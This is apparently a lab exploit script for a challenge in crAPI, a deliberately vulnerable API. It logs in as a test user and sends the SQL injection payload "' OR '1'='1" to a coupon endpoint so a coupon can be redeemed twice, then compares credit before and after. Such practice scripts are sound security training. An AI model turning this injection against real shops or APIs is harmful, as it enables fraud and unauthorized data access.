#!/usr/bin/env python3
"""Challenge 13: SQL Injection - Redeem coupon twice"""
import argparse, sys
from pathlib import Path
from typing import Optional, Dict, Any
import requests, yaml

def load_config(path: str) -> dict:
    with open(path, "r") as f:
        return yaml.safe_load(f)

def login(base_url: str, email: str, password: str, timeout: float = 15) -> Optional[str]:
    try:
        r = requests.post(f"{base_url.rstrip('/')}/identity/api/auth/login",
                         json={"email": email, "password": password}, timeout=timeout)
        return r.json().get("token") or r.json().get("access_token")
    except:
        return None

def get_credit(base_url: str, token: str, timeout: float = 15) -> Optional[float]:
    try:
        r = requests.get(f"{base_url.rstrip('/')}/identity/api/v2/user/dashboard",
                        headers={"Authorization": f"Bearer {token}"}, timeout=timeout)
        d = r.json()
        for k in ("available_credit", "balance", "credit"):
            if k in d:
                return d[k]
        return None
    except:
        return None

def apply_coupon_injection(base_url: str, token: str, coupon_code: str, amount: int = 75, timeout: float = 15) -> Optional[Dict[str, Any]]:
    headers = {"Authorization": f"Bearer {token}", "Content-Type": "application/json"}
    payload = {"coupon_code": coupon_code, "amount": amount}
    try:
        r = requests.post(f"{base_url.rstrip('/')}/workshop/api/shop/apply_coupon",
                          json=payload, headers=headers, timeout=timeout)
        return {"_status": r.status_code, **r.json()}
    except:
        return None

def main():
    parser = argparse.ArgumentParser(description="Challenge 13: SQL Injection - Coupons")
    parser.add_argument("--config", default="../crapi_config.yaml")
    parser.add_argument("--user-email", default="mike1@my.lab")
    parser.add_argument("--coupon-code", default="TRAC075")
    parser.add_argument("--amount", type=int, default=75)
    args = parser.parse_args()

    cfg = load_config(Path(args.config))
    base_url = cfg["target"]["base_url"]
    password = cfg["known_users"]["password"]

    print(f"[*] Challenge 13: SQL Injection - Redeem Coupon Twice\n[*] Target: {base_url}\n" + "-"*60)

    token = login(base_url, args.user_email, password)
    if not token:
        print("[!] Login failed"); sys.exit(1)
    print("[+] Logged in")

    print(f"\n[*] SQL Injection: Applying coupon with SQL bypass...")
    sql_payload = f"{args.coupon_code}' OR '1'='1"
    print(f"[!] Payload: {sql_payload}")

    credit_before = get_credit(base_url, token)
    response = apply_coupon_injection(base_url, token, sql_payload, args.amount)
    if response:
        credit_after = get_credit(base_url, token)
        msg = response.get("message", "")
        applied = "credit" in response and credit_before is not None and credit_after is not None and credit_after > credit_before
        if applied:
            print(f"[+] SUCCESS! Coupon applied via SQL injection")
            print(f"[+] Credit: {credit_before} -> {credit_after}")
            print(f"[+] Response: {response}")
            print(f"[!] VULNERABLE: SQL Injection allows bypassing coupon validation")
        else:
            print(f"[*] HTTP {response.get('_status')} Response: {msg or response}")
            if "already claimed" in msg.lower():
                print(f"[*] The SQLi matched the coupon (bypassed exact-code check), but the")
                print(f"[*] 'already claimed' guard blocked re-application in this lab version.")
            elif "not found" in msg.lower():
                print(f"[*] Coupon not found for this injection payload.")
            else:
                print(f"[*] Coupon was not applied (no credit change).")
    else:
        print("[!] Request failed")

if __name__ == "__main__":
    main()
